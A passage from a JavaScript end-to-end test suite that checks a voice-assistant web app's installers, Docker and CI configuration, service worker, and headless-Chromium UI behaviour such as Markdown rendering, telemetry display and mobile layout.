      assert.equal(buf.readUInt32BE(16), w, `${rel} expected width ${w}`);
      assert.equal(buf.readUInt32BE(20), h, `${rel} expected height ${h}`);
    }
  });

  test('[F19] index.html links PNG apple-touch-icon & allows user pinch zoom', () => {
    const html = readRepoText('index.html');
    assert.match(html, /<link[^>]*rel=["']apple-touch-icon["'][^>]*apple-touch-icon\.png/i);
    assert.doesNotMatch(html, /maximum-scale\s*=\s*1(\b|["',])|user-scalable\s*=\s*no/i);
  });

  test('[F19] sw.js passes node --check, is >=v5.0, skips /api/ & external weights, has offline navigate fallback', () => {
    const abs = repoPath('sw.js');
    const check = spawnSync(process.execPath, ['--check', abs], { encoding: 'utf8' });
    assert.equal(check.status, 0, `sw.js syntax error: ${check.stderr}`);
    const sw = readRepoText('sw.js');
    assert.match(sw, /v([5-9]|\d{2,})(?:\.\d+)?/i, 'sw.js cache version must be >= v5.0');
    assert.match(sw, /\/api\//, 'sw.js must explicitly bypass /api/ routes');
    assert.match(sw, /location\.origin|origin\s*!==|onnx|wasm/i, 'sw.js must skip cross-origin/model streams');
    assert.match(sw, /mode\s*===\s*['"]navigate['"]/, 'sw.js must implement offline navigation fallback');
  });
});

describe('Tier 1 — [F20] All-OS Installers, Docker Stack, CI/CD & Docs', () => {
  test('[F20] installers/install.sh passes bash -n & includes Node >=22, launchd PATH, systemd linger, Termux & --uninstall', () => {
    const abs = repoPath('installers/install.sh');
    const check = spawnSync('bash', ['-n', abs], { encoding: 'utf8' });
    assert.equal(check.status, 0, `install.sh syntax error: ${check.stderr}`);
    const sh = readRepoText('installers/install.sh');
    assert.match(sh, /22/, 'install.sh must enforce Node >=22');
    assert.match(sh, /--uninstall/, 'install.sh must support --uninstall');
    assert.match(sh, /EnvironmentVariables/, 'macOS launchd plist must configure EnvironmentVariables/PATH');
    assert.match(sh, /loginctl|linger|WorkingDirectory/i, 'Linux systemd unit must support WorkingDirectory/linger');
    assert.match(sh, /termux/i, 'install.sh must include Android Termux support');
  });

  test('[F20] installers/install.ps1 enforces Node >=22, checks git, creates majoris.cmd & supports -Uninstall', () => {
    const ps = readRepoText('installers/install.ps1');
    assert.match(ps, /22/, 'install.ps1 must enforce Node >=22');
    assert.match(ps, /\bgit\b/i, 'install.ps1 must verify git availability');
    assert.match(ps, /majoris\.cmd/i, 'install.ps1 must install majoris.cmd shim');
    assert.match(ps, /-Uninstall|\$Uninstall/i, 'install.ps1 must support -Uninstall');
  });

  test('[F20] installers/Dockerfile installs python3+git, runs non-root USER node & defines HEALTHCHECK', () => {
    const df = readRepoText('installers/Dockerfile');
    assert.match(df, /python3/i, 'Dockerfile must install python3');
    assert.match(df, /\bgit\b/i, 'Dockerfile must install git');
    assert.match(df, /^\s*USER\s+node\b/m, 'Dockerfile must run as non-root USER node');
    assert.match(df, /^\s*HEALTHCHECK\b/m, 'Dockerfile must define HEALTHCHECK');
  });

  test('[F20] .dockerignore excludes sensitive/coord paths & docker-compose.yml defines voice profile', () => {
    const di = readRepoText('.dockerignore');
    for (const pat of ['.git', '.agents', 'PROJECT.md', 'TEST_INFRA.md', 'TEST_READY.md']) {
      assert.ok(di.includes(pat), `.dockerignore must exclude ${pat}`);
    }
    const dc = readRepoText('installers/docker-compose.yml');
    assert.doesNotMatch(dc, /\/root\/\.majoris/, 'docker-compose.yml must not mount /root/.majoris');
    assert.match(dc, /profiles:[\s\S]*voice/i, 'docker-compose.yml must define optional voice profile');
  });

  test('[F20] .github/workflows/ci-pages.yml stages only static web files into _site/, triggers push+PR & runs lint gates', () => {
    const ci = readRepoText('.github/workflows/ci-pages.yml');
    assert.doesNotMatch(ci, /path:\s*['"]?\.['"]?\s*$/m, 'ci-pages.yml must NOT deploy raw repo root "."');
    assert.match(ci, /_site/, 'ci-pages.yml must stage static files into _site');
    assert.match(ci, /pull_request/, 'ci-pages.yml must run on pull_request');
    assert.match(ci, /node\s+--check/, 'ci-pages.yml must run node --check');
    assert.match(ci, /bash\s+-n/, 'ci-pages.yml must run bash -n');
  });
});

// ===========================================================================
// REAL HEADLESS CHROMIUM BATCH FOR TIER 1 ([F12], [F14], [F16], [F17], [F18], [F19])
// Single browser launch, isolated fresh context per scenario!
// ===========================================================================
describe('Tier 1 — Real Headless Chromium Feature Verification ([F12, F14, F16, F17, F18, F19])', () => {
  let staticSrv;
  let daemon;
  let mockLlm;
  let mockTts;
  let fixturesEnv;
  let browserById = {};

  before(async () => {
    fixturesEnv = createIsolatedEnv('majoris-e2e-t1fix-');
    const fixtures = writeFixturesToDir(path.join(fixturesEnv.rootDir, 'fixtures'));
    staticSrv = await startStaticPwaServer();
    mockLlm = await startMockLlmServer({ defaultReply: 'Streamed **mock** answer.' });
    mockTts = await startMockTtsServer();
    daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: mockTts.url },
    });

    const out = await runBrowserE2E(
      {
        scenarios: [
          'boot_standalone_desktop',
          'boot_standalone_mobile',
          'boot_daemon_desktop',
          'arc_core_contract',
          'voice_worker_and_engine',
          'local_brain_and_neural_engine',
          'spatial_hud_contract',
          'spatial_transposition_journey',
          'dialogue_markdown_reload_xss',
        ],
        staticUrl: staticSrv.url,
        daemonUrl: daemon.url,
        mockLlmUrl: mockLlm.url,
        mockTtsUrl: mockTts.url,
        fixtures,
        stubExternalFonts: true,
        timeoutMs: 15000,
      },
      120000,
    );

    for (const r of out.results || []) {
      browserById[r.id] = r;
    }
  });

  after(async () => {
    await daemon?.stop();
    await staticSrv?.stop();
    await mockLlm?.stop();
    await mockTts?.stop();
    fixturesEnv?.cleanup();
  });

  test('[F12] Chromium ttsWorker.js boots with crossOriginIsolated=false & VoiceEngine.unlockAudio/getEngineState work', () => {
    const r = browserById.voice_worker_and_engine;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.crossOriginIsolated, false);
    assert.equal(r.assertions.workerCheck?.spawned, true, `ttsWorker failed: ${r.assertions.workerCheck?.error}`);
    assert.equal(r.assertions.workerCheck?.replied, true, 'ttsWorker must reply to status message');
    assert.equal(r.assertions.missingVoiceEngine, false, 'VoiceEngine export missing');
    assert.equal(r.assertions.unlockOk, true);
    assert.equal(r.assertions.suspendedState, 'suspended');
    assert.equal(r.assertions.resumedState, 'running');
    assert.ok(r.assertions.engineState && typeof r.assertions.engineState === 'object');
  });

  test('[F14] Chromium NeuralEngine.probeCapabilities/getStatus & LocalBrain.run offline prompt + mission loop', () => {
    const r = browserById.local_brain_and_neural_engine;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.neuralResult?.missing, false, 'NeuralEngine export missing');
    assert.ok(r.assertions.neuralResult?.caps && typeof r.assertions.neuralResult.caps === 'object');
    assert.ok(r.assertions.neuralResult?.status && typeof r.assertions.neuralResult.status === 'object');
    assert.equal(r.assertions.brainResult?.missing, false, 'LocalBrain export missing');
    assert.ok(String(r.assertions.brainResult?.offlineReply || '').includes('148'));
    assert.equal(r.assertions.brainResult?.hasMissionLoop, true);
    assert.equal(r.assertions.brainResult?.missionLoopSafe, true);
  });

  test('[F16] Chromium SpatialHud exports class with all required contract methods', () => {
    const r = browserById.spatial_hud_contract;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.missingSpatialHud, false, 'SpatialHud export missing');
    for (const [m, present] of Object.entries(r.assertions.methods || {})) {
      assert.equal(present, true, `SpatialHud missing method ${m}()`);
    }
  });

  test('[F16] Chromium SpatialHud dual-layer .holo-xray-layer + .holo-media-layer & X-Ray Peel slider invariant', () => {
    const r = browserById.spatial_hud_contract;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.hasXrayLayer, true, 'Missing .holo-xray-layer');
    assert.equal(r.assertions.hasMediaLayer, true, 'Missing .holo-media-layer');
    assert.ok(r.assertions.peel, 'Missing X-Ray Peel slider measurements');
    const { minState, maxState } = r.assertions.peel;
    assert.equal(minState.winOp, 1, 'Outer .holo-win must stay opacity 1');
    assert.equal(maxState.winOp, 1, 'Outer .holo-win must stay opacity 1');
    assert.equal(minState.xrayOp, 1, '.holo-xray-layer must stay opacity 1');
    assert.equal(maxState.xrayOp, 1, '.holo-xray-layer must stay opacity 1');
    assert.ok(Math.abs(maxState.mediaOp - minState.mediaOp) >= 0.4, 'X-Ray Peel slider must modulate .holo-media-layer');
  });

  test('[F16] Chromium SpatialHud collision-aware spawn stays clear of Arc Core & revokes blob URLs on close', () => {
    const r = browserById.spatial_hud_contract;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.insideViewport, true, 'Spawned window must stay inside viewport');
    assert.equal(r.assertions.overlapsCenter, false, 'Spawned window must not overlap Arc Core center');
    assert.equal(r.assertions.revokedBlob, true, 'closeWindow must call URL.revokeObjectURL for blob media');
  });

  test('[F17] Chromium HolographicArcCore supports all 8 kinematic modes (idle..alert)', () => {
    const r = browserById.arc_core_contract;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.missingClass, false);
    for (const mode of ['idle', 'listening', 'thinking', 'tool_exec', 'speaking', 'transposing', 'loading', 'alert']) {
      assert.equal(r.assertions.modeResults?.[mode], mode, `ArcCore must support mode "${mode}"`);
    }
  });

  test('[F17] Chromium HolographicArcCore implements setTether, setAudioProvider, setFrameCallback, setPaused & getPerfMetrics', () => {
    const r = browserById.arc_core_contract;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.hasSetTether, true);
    assert.equal(r.assertions.hasSetAudioProvider, true);
    assert.equal(r.assertions.hasSetFrameCallback, true);
    assert.equal(r.assertions.hasSetPaused, true);
    assert.equal(r.assertions.hasGetPerfMetrics, true);
    assert.ok(r.assertions.callsBeforePause >= 3, 'setFrameCallback must fire on animation frames');
    assert.ok(r.assertions.perf && r.assertions.perf.fps > 0 && r.assertions.perf.frameMs < 12);
  });

  test('[F17] Chromium Desktop HUD boots obsidian bg, empty spatial stage, zero OS emojis & #wf-topic-form no-reload', () => {
    const r = browserById.boot_standalone_desktop;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.deepEqual(r.pageErrors, []);
    assert.equal(r.assertions.bodyBg, 'rgb(1, 7, 15)');
    assert.equal(r.assertions.spatialWindowsOnBoot, 0);
    assert.equal(r.assertions.spatialIframesOnBoot, 0);
    assert.deepEqual(r.assertions.chromeEmojis, [], 'HUD chrome must have zero OS color emojis');
    assert.equal(r.assertions.wfNoReload, true, '#wf-topic-form Enter must never reload page');
    assert.equal(r.assertions.wfUrlClean, true);
  });

  test('[F18] Chromium Standalone mode displays honest telemetry (zero fabricated host CPU% reading)', () => {
    const r = browserById.boot_standalone_desktop;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.doesNotMatch(r.assertions.daemonPillText, /daemon\s+live/i);
    assert.doesNotMatch(
      r.assertions.cpuText,
      /^\d+(?:\.\d+)?%$/,
      `Standalone mode must NOT fabricate host CPU% (got "${r.assertions.cpuText}")`,
    );
  });

  test('[F18] Chromium Local Daemon mode displays live telemetry & non-clipped #daemon-pill', () => {
    const r = browserById.boot_daemon_desktop;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.deepEqual(r.pageErrors, []);
    assert.match(r.assertions.daemonPillText, /live|daemon|online/i);
    assert.equal(r.assertions.daemonPillClipped, false, '#daemon-pill must not clip text');
    assert.match(r.assertions.cpuText, /^\d+(?:\.\d+)?%$/, 'Live daemon mode must display real CPU%');
    assert.match(r.assertions.ramText, /^\d+(?:\.\d+)?%$/, 'Live daemon mode must display real RAM%');
  });

  test('[F18] Chromium Markdown renderer outputs H1-H3, ol/ul, blockquote, hr, table, literal inline code & Copy button', () => {
    const r = browserById.dialogue_markdown_reload_xss;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    const md = r.assertions.markdown;
    assert.ok(md && md.hasBody);
    assert.ok(md.h1 >= 1 && md.h2 >= 1 && md.h3 >= 1, 'Expected H1, H2, H3 headings');
    assert.ok(md.olLi >= 2 && md.ulLi >= 2, 'Expected ordered and unordered lists');
    assert.ok(md.blockquote >= 1 && md.hr >= 1, 'Expected blockquote and hr');
    assert.ok(md.tableTh >= 2 && md.tableTd >= 2, 'Expected Markdown table');
    assert.equal(md.literalInlineCode, true, 'Expected literal inline code a * b * c');
    assert.equal(md.inlineHasEm, false, 'Inline code must not parse asterisks into <em>');
    assert.ok(md.copyButtonCount >= 1, 'Fenced code blocks must render a Copy button');
  });

  test('[F18] Chromium multi-session chat persists across reload & uses <textarea id="cmd-input">', () => {
    const r = browserById.dialogue_markdown_reload_xss;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.equal(r.assertions.cmdTagName, 'TEXTAREA', '#cmd-input must be an auto-growing <textarea>');
    assert.equal(r.assertions.shiftEnterMultiline, true, 'Shift+Enter must insert newline');
    assert.equal(r.assertions.persistedAfterReload, true, 'Chat messages must persist across page reload');
  });

  test('[F18] Chromium Glass-Box trace rows expand & active-artifact omnibar chip clears on close', () => {
    const d = browserById.boot_daemon_desktop;
    assert.ok(d && d.ok, `Daemon scenario error: ${d?.error}`);
    assert.equal(d.assertions.traceInfo?.expandedHasDetail, true, 'Clicking Glass-Box trace row must expand structured detail');

    const s = browserById.spatial_transposition_journey;
    assert.ok(s && s.ok, `Spatial scenario error: ${s?.error}`);
    assert.equal(s.assertions.csv?.chipBeforeClose?.visible, true, '1-tap Query must show active-artifact omnibar chip');
    assert.equal(s.assertions.csv?.chipAfterClose?.visible, false, 'Closing spatial window must clear omnibar artifact chip');
  });

  test('[F19] Chromium Mobile 390x844 has zero overflow, visible telemetry strip, >=44px touch targets & Camera/Glass-Box', () => {
    const r = browserById.boot_standalone_mobile;
    assert.ok(r && r.ok, `Scenario error: ${r?.error}`);
    assert.deepEqual(r.pageErrors, []);
    assert.equal(r.assertions.hasOverflow, false, 'Mobile 390x844 must have zero horizontal overflow');
    assert.equal(r.assertions.mobileTelemetryVisible, true, 'Mobile telemetry strip must be visible at 390x844');
    assert.equal(r.assertions.cameraVisible, true, 'Camera vision button must be visible at 390x844');
    assert.equal(r.assertions.glassboxDrawerOpens, true, 'Glass-Box drawer must open at 390x844');
    const micH = r.assertions.touchTargets?.['#btn-mic']?.height ?? 0;
    assert.ok(micH >= 44, `Expected #btn-mic touch target >= 44px on mobile, got ${micH}px`);
  });
});
